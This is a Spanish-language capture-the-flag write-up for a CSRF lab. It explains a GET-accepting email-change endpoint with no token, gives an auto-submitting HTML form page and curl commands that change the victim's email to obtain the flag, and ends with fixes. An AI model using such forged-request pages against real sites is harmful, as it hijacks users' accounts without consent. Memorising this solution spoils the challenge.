# Solución: CSRF - Cambio de estado sin token

## Vulnerabilidad

Cross-site request forgery (CWE-352). El endpoint `/change-email` acepta `GET` y `POST` (`app.all`),
cambia el email de la sesión sin ningún token anti-CSRF y sin comprobar el origen de la petición. La
cookie de sesión es `SameSite=Lax`, que el navegador sí envía en una navegación de nivel superior con
`GET` desde otro sitio: una página del atacante puede cambiar el email de la víctima. Si el email nuevo
es `flag@ctf.local`, la aplicación responde con la flag.

## Herramientas

Navegador y un editor de texto; `curl` para comprobarlo.

## Pasos

1. Visita `http://<IP>/account`: la aplicación crea una sesión de la usuaria "victima" y muestra su
   email (`victima@example.com`). El aviso de la página fija el objetivo: que la cuenta cambie su correo a
   `flag@ctf.local` mediante una petición lanzada desde otra página. El formulario para cambiarlo no tiene
   ningún campo token oculto.
2. Crea una página maliciosa, `csrf.html`, que mande el navegador de la víctima al endpoint vulnerable
   con un `GET`:

   ```html
   <!doctype html>
   <html><body>
     <form id="f" action="http://<IP>/change-email" method="GET">
       <input type="hidden" name="email" value="flag@ctf.local">
     </form>
     <script>document.getElementById('f').submit();</script>
   </body></html>
   ```

   El formulario no tiene botón: el `<script>` lo envía en cuanto la página carga. El navegador navega a
   `http://<IP>/change-email?email=flag@ctf.local` y, como es una navegación de nivel superior con `GET`,
   adjunta la cookie de sesión `SameSite=Lax` de la víctima aunque la petición salga de otra página.
3. Ábrela (por ejemplo, como archivo local o servida con `python3 -m http.server`) en el mismo navegador
   donde tienes la sesión de la víctima: el formulario se envía solo, con su cookie, y la respuesta dice
   "¡Felicidades! Flag: ...".
4. Lo mismo con `curl`, reutilizando la cookie de la sesión:

   ```bash
   curl -c c.txt http://<IP>/account > /dev/null
   curl -b c.txt 'http://<IP>/change-email?email=flag@ctf.local'
   ```

## La flag

Cambia en cada instancia: tiene la forma `CTF{..._<16 caracteres hexadecimales>}`.

## Cómo se corrige

Aceptar cambios de estado solo por `POST`, exigir un token anti-CSRF ligado a la sesión (por ejemplo
`csurf` o el patrón de doble cookie), comprobar las cabeceras `Origin`/`Referer` y usar
`SameSite=Strict` en la cookie de sesión.
